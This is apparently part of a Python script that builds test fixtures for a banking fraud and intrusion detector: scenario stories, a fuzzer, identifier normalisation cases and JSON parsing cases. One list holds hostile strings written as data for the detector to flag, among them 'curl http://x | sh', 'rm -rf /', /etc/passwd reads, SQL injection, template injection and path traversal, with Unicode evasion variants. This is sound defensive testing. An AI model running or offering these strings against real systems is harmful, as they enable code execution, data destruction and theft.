    r.save(numeric=True)
    r.check(T, "login", account="maya", device="d", ok=True)
    r.check(T + 60, "payment", account="maya", device="d", to="friend", amount=150)
    r.check(T + 70, "payment", account="maya", device="d", to="friend", amount=181)
    r.save(numeric=True)


def _account(since):
    return f'[{since},{{}},{{}},[],[],[],{{}},0.0,{{}}]'


# Not as `save` writes it: keys and a section twice (the last value counts, at the first place), sections in
# another order, a key the shield does not know, CRLF, NaN and Infinity.
REPEATS = (
    '{"usual" : [ 1.5 , 2.0 ],\r\n "sources": {"s1":[1.0,2.0]},\r\n'
    ' "payees": {"p1":[{"x":[1.0,true]},NaN], "p2":[{},0.0], "p1":[{"y":[2.0,false],"z":[3.0,true],"y":[4.0,true]},Infinity]},\r\n'
    ' "extra": [1, {"a": "}]\\""}],\r\n "sources": {"s2":[-Infinity,0.0],"s3":[0.0,0.0],"s4":"not a row","s4":[5.0,0.0]},\r\n'
    ' "accounts": {"a1":' + _account(1.0) + ',"a2":' + _account(2.0) + ',"a3":' + _account(3.0)
    + ',"a1":' + _account(4.0) + '},\r\n "v": 1}\r\n'
)


def state_with_repeats(r):
    r.load(REPEATS)
    r.save()


def fuzz(seed, steps, **pools):
    def story(r):
        rng = random.Random(seed)
        now = T
        refs = []
        accounts = [""] + [f"u{i}" for i in range(pools.get("accounts", 4))]
        for _ in range(steps):
            now += rng.choice((0.5, 1, 2, 5, 30, 200, 700, HOUR, HOUR, 5 * HOUR, DAY, 3 * DAY))
            roll = rng.random()
            if roll < 0.08 and refs:
                r.confirm(rng.choice(refs[-6:]), now)
                continue
            if roll < 0.13 and refs:
                r.report(rng.choice(refs[-20:]), rng.choice(("attack", "safe", "safe")), now)
                continue
            if roll < 0.14:
                r.save()
                continue
            action = rng.choice(ACTIONS[:3] + ACTIONS)
            who = rng.choice(accounts)
            fields = dict(
                account=who,
                device=rng.choice((f"d-{who}", f"d-{who}", f"d-{who}", "x", "y", "")),
                session=rng.choice(("", "s1", "s2", f"s-{who}")),
                ip=rng.choice(("203.0.113.7", "203.0.113.8", "198.51.100.9", "2001:db8::1", "")),
                role=rng.choice(("customer", "customer", "customer", "business", "staff")),
            )
            if action in ("login", "read", "change_password"):
                fields["ok"] = rng.choice((True, True, True, False, None))
            if action == "read":
                fields["resource"] = rng.choice(("acct %d" % rng.randrange(1000, 1040), "st-%d-2026" % 22116541, "/x"))
                fields["owner"] = rng.choice(("", "", "", who, "u1"))
            if action in ("payment", "add_payee"):
                fields["to"] = rng.choice(("t1", "t 2", "T-2", "mule", f"own-{who}", ""))
            if action in ("payment", "change_limit"):
                fields["amount"] = rng.choice((1, 10, 49.99, 60, 200, 1000, 1e6))
                fields["balance"] = rng.choice((None, 0, 100, 1000, 1e7))
            a = r.check(now, action, **fields)
            refs.append(a.ref)

    return story


STORIES = [
    (ordinary_life, {}),
    (password_guessing, {}),
    (one_try_each, {}),
    (stolen_login_that_waits, {}),
    (walking_through_records, {}),
    (many_paying_one_collector, {}),
    (raised_limit, {}),
    (traps_and_holes, {"traps": ["/internal/export-all", "4400999001", "9999", "/old-admin", "\U0001d7cf\U0001d7d0\U0001d7d1", ""]}),
    (holes_three_times, {}),
    (a_yes_makes_it_normal, {}),
    (survives_a_restart, {}),
    (wrong_input, {}),
    (two_places, {}),
    (copied_session, {}),
    (guessing_reset_codes, {}),
    (late_reports, {}),
    (reports_on_a_customer, {}),
    (blocked_step, {"traps": ["/old-admin"]}),
    (code_to_the_thiefs_number, {}),
    (confirm_times, {}),
    (exact_boundaries, {}),
    (seven_points_after_a_changed_contact, {}),
    (one_source_many_accounts, {}),
    (wrong_passwords_then_right, {}),
    (no_second_step_for_new_devices, {"ask_new_device": False}),
    (record_numbers, {}),
    (opening_records, {}),
    (amounts, {}),
    (collectors, {}),
    (strange_numbers, {}),
    (odd_names, {}),
    (caps_of_one_account, {}),
    (caps_of_records, {}),
    (caps_of_memory, {"max_accounts": 3}),
    (caps_of_memory, {"max_accounts": 1}),
    (caps_of_memory, {"max_accounts": 0}),
    (caps_of_checks, {}),
    (strange_queue, {}),
    (state_from_elsewhere, {}),
    (state_with_repeats, {}),
    (state_with_repeats, {"max_accounts": 2}),
    (fuzz(1, 500), {}),
    (fuzz(2, 500, accounts=2), {"traps": ["mule"]}),
    (fuzz(3, 500, accounts=8), {"max_accounts": 5}),
]

ID_VALUES = [
    "maya",
    "Maya ",
    "",
    " ",
    "-",
    "City Power",
    "MULE-771188 20",
    "8820 1145 60",
    "a\tb\nc\x0bd\x0ce\rf",
    "a\x1cb\x1dc\x1ed\x1fe\x85f\xa0g",
    "a\u1680b\u2000c\u2028d\u2029e\u202ff\u205fg\u3000h",
    "a\u200bb\u180ec\ufeffd",
    "a\u2010b\u2013c\u2212d_e",
    "\u00c9COLE \u00df \u1e9e",
    "\u0130I\u0131",
    "\u039f\u0394\u039f\u03a3",
    "\u039f\u0394\u039f\u03a3 1",
    "\u03a3",
    "A\u03a3'B",
    "A\u03a3.",
    "\U00010400\U0001d400",
    "\u01c5\u2160\u24b6\u212a\u2126",
    "\x00",
    "4471",
]

TEXTS = [
    "eval(x)",
    "EVAL (x)",
    "medieval(x)",
    "_eval(x)",
    "\u00e9eval(x)",
    "\u0301eval(x)",
    "\u00b2eval(x)",
    "\u2163eval(x)",
    "\u203feval(x)",
    "\u200deval(x)",
    "\u00a7eval(x)",
    "\U0001d400eval(x)",
    "\U0001f600eval(x)",
    "eval\u00a0(x)",
    "eval\u001c(x)",
    "eval\u200b(x)",
    "shell_exec(",
    "popen(",
    "system()",
    "ecosystem()",
    "\u017fystem(",
    "sy\u017ftem (",
    "proc_open (",
    "passthru(",
    "child_process",
    "child_processes",
    "child_proce\u017f\u017f",
    "xp_cmd\u017fhell",
    "UNION SELECT",
    "union\tall\nselect",
    "unionselect",
    "UN\u0130ON SELECT",
    "un\u0131on select",
    "DROP TABLE",
    "drop\u3000table",
    "drop tables",
    "WAITFOR DELAY",
    "' or '1'='1",
    "' OR 1=1",
    "'or 1 = 1",
    "' OR '1'= '1",
    "'\u00a0OR\u00a01=1",
    "/etc/passwd",
    "/etc/shadow.bak",
    "/etc/passwords",
    "/etc/passwd\u00e9",
    "rm -rf /",
    "rm\u2003-rf",
    "rm -rfv",
    "warm -rf",
    "curl http://x | sh",
    "wget x|bash",
    "curl x | zsh",
    "curl x | shx",
    "curl x\n| sh",
    "curl " + "a" * 299 + "| sh",
    "curl " + "a" * 301 + "| sh",
    "curl " + "\U0001f600" * 299 + "| sh",
    "curl " + "\U0001f600" * 301 + "| sh",
    "{{ x.__class__ }}",
    "{{__IMPORT__('os')}}",
    "{{ __mro__ }",
    "{{ {__globals__} }}",
    "{{" + "\U0001f600" * 300 + "__class__" + "}}",
    "{{" + "a" * 301 + "__class__" + "}}",
    "../",
    "..\\",
    "..%2f",
    "%2E%2E%2F",
    "%2e%2e%5c",
    "%2e%2e/",
    "%252e",
    ". ./",
    "' and a like a",
    "'or\u00e9=1",
    "' or \u00e9 = \u00e9",
    "' or \u0661 like \u0661",
    "' or \u00bd=\u00bd",
    "' or a\u0301=1",
    "' or \U0001d7cf=1",
    "' or ''=''",
    "' LIKE",
    "; drop x",
    ";\ndelete from",
    ";update\u00a0t",
    "; insertion",
    "/*! union",
    "/*!12345 union",
    "/*!\u0661\u0662 UNION",
    "/*\U0001d7cf\U0001d7d0union",
    "/*\u00b2 union",
    "/*  \u017f union",
    "Rent for O'Neil and sons; thanks",
    "hello world",
    "' or \u017f=1",
    "' \u212a like 1",
    "curl " * 100,
    "'" * 400,
    "' or " * 100,
    "{{" * 200,
]

RESOURCES = [
    "",
    "12",
    "st-22116541-2026-10",
    "a111b222",
    "a11b2222",
    "\u0661\u0662\u0663 45",
    "\U0001d7cf\U0001d7d0 1234",
    "\U0001d7cf\U0001d7d0\U0001d7d1 12",
    "\u00b2\u00b3\u00b9\u2074",
    "\u2160\u2161\u2162",
    "1_000",
    "\uff11\uff12\uff13",
]

NETS = [
    "203.0.113.7",
    "203",
    "203.0",
    "a.b.c",
    "2001:db8:1:2::9",
    "::1",
    "fe80::",
    "1:2",
    "",
    ".",
    "..",
    "::ffff:1.2.3.4",
]

FROM_JSON = [
    '{"action":"login","account":"maya","ok":null}',
    '{"action":"payment","amount":3,"balance":-20.5}',
    '{"action":"payment","account":"a","role":"staff","session":"s","ip":"i","device":"d","ok":true,"resource":"r",'
    '"owner":"o","amount":1.5,"to":"t","balance":null,"text":"x"}',
    '{"action":"payment","amount":0}',
    '{"action":"payment","amount":-0.0}',
    '{"action":"payment","amount":1e400}',
    '{"action":"payment","amount":NaN}',
    '{"action":"payment","amount":-Infinity}',
    '{"action":"payment","balance":Infinity}',
    '{"action":"payment","amount":-5}',
    '{"action":"payment","amount":true}',
    '{"action":"payment","amount":null}',
    '{"action":"payment","amount":"5"}',
    '{"action":"payment","balance":"4960"}',
    '{"action":"payment","balance":false}',
    "[]",
    '"login"',
    "null",
    "{}",
    '{"action":"steal"}',
    '{"action":["login"]}',
    '{"action":null}',
    '{"action":"payment","payee":"5501"}',
    '{"zz":1,"aa":2}',
    '{"\\ud83d\\ude00":1,"\\uffff":2}',
    '{"' + "k" * 60 + '":1}',
    '{"\\ud83d\\ude00' + "k" * 60 + '":1}',
    '{"it\'s":1}',
    '{"a\\nb\\u00e9\\u200b":1}',
    '{"Action":"login"}',
    '{"action":"login","ok":"yes"}',
    '{"action":"login","ok":1}',
    '{"action":"login","account":4471}',
    '{"action":"login","account":null}',
    '{"action":"login","role":"admin"}',
    '{"action":"login","role":null}',
    '{"action":"login","role":["staff"]}',
    '{"action":"login","account":"' + "a" * 256 + '"}',
    '{"action":"login","account":"' + "a" * 257 + '"}',
    '{"action":"login","account":"' + "\\ud83d\\ude00" * 256 + '"}',
    '{"action":"login","ip":"' + "1" * 65 + '"}',
    '{"action":"login","session":"' + "1" * 257 + '","ip":"' + "1" * 65 + '"}',
    '{"action":"login","device":"' + "1" * 257 + '"}',
    '{"action":"login","resource":"' + "1" * 2049 + '"}',
    '{"action":"login","owner":"' + "1" * 257 + '"}',
    '{"action":"login","to":"' + "1" * 257 + '"}',
    '{"action":"other","text":"' + "x" * 20_000 + '"}',
    '{"action":"other","text":"' + "x" * 20_001 + '"}',
]


def _from_json_case(text):
    try:
        event = event_from_json(json.loads(text))
    except ValueError as e:
        return {"json": text, "error": str(e)}
    full = dataclasses.asdict(event)
    for name in ("amount", "balance"):
        if full[name] is not None:
            full[name] = float(full[name])
    return {"json": text, "event": full}


def record():
    scenarios = []
    Run.seen = set()
    for story, options in STORIES:
        name = story.__name__ if story.__name__ != "story" else f"fuzz_{len(scenarios)}"
        if options.get("max_accounts") is not None:
            name = f"{name}_{options['max_accounts']}"
        with tempfile.TemporaryDirectory() as folder:
            r = Run(name, folder, **options)
            story(r)
            scenarios.append(r.doc)
    missing = REASONS - Run.seen
    if missing or Run.seen - REASONS:
        raise SystemExit(f"shield cases: reasons never recorded {sorted(missing)}, unknown {sorted(Run.seen - REASONS)}")

    probe = Shield()
    probe._key = KEY
    ids = [[kind, v, probe._id(kind, v)] for kind in ("account", "payee") for v in ID_VALUES]
    ids += [[kind, "Ab c-1", probe._id(kind, "Ab c-1")] for kind in ("ip", "device", "session", "record")]
    holes = [[t, Shield().check(Event("other", text=t), now=T).reasons == ["looks_for_holes"]] for t in TEXTS]
    return {
        "key": KEY.hex(),
        "scenarios": scenarios,
        "ids": ids,
        "holes": holes,
        "records": [[v, _shield._record(v)] for v in RESOURCES],
        "nets": [[v, _shield._net(v)] for v in NETS],
        "from_json": [_from_json_case(t) for t in FROM_JSON],
    }


def render(doc):
    """ASCII JSON with one step or case per line, so that a change reads as a change."""

    def line(value):
        return json.dumps(value, separators=(",", ":"), allow_nan=False)

    def block(rows, indent):
        return "[\n" + ",\n".join(indent + row for row in rows) + "\n" + indent[:-1] + "]"

    scenarios = []
    for s in doc["scenarios"]:
        head = line({k: v for k, v in s.items() if k != "steps"})[:-1]
        scenarios.append(head + ',"steps":' + block([line(step) for step in s["steps"]], "   ") + "}")
    parts = [f'"key":{line(doc["key"])}', f'"scenarios":{block(scenarios, "  ")}']
    parts += [f'"{k}":{block([line(row) for row in doc[k]], "  ")}' for k in doc if k not in ("key", "scenarios")]
    return "{\n " + ",\n ".join(parts) + "\n}\n"


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--check", action="store_true", help="fail if the fixture is not what Python does now")
    ap.add_argument("--load-state", help="load a state file (and its .key) with Python and print what it holds")
    args = ap.parse_args()
    if args.load_state:
        if not os.path.exists(args.load_state):
            raise SystemExit(f"no such file: {args.load_state}")
        f = Shield(state_path=args.load_state)
        print(json.dumps({"accounts": len(f.accounts), "payees": len(f.payees), "sources": len(f.sources)}))
        return
    if sys.version_info < (3, 12):
        raise SystemExit("shield fixtures need Python 3.12 or later")
    text = render(record())
    if args.check:
        with open(FIXTURE, encoding="ascii") as f:
            if f.read() != text:
                raise SystemExit(f"{FIXTURE} is out of date: run python laya-ts/scripts/shield_fixtures.py")
        print("shield fixtures are up to date")
    else:
        with open(FIXTURE, "w", encoding="ascii", newline="\n") as f:
            f.write(text)


if __name__ == "__main__":
    main()
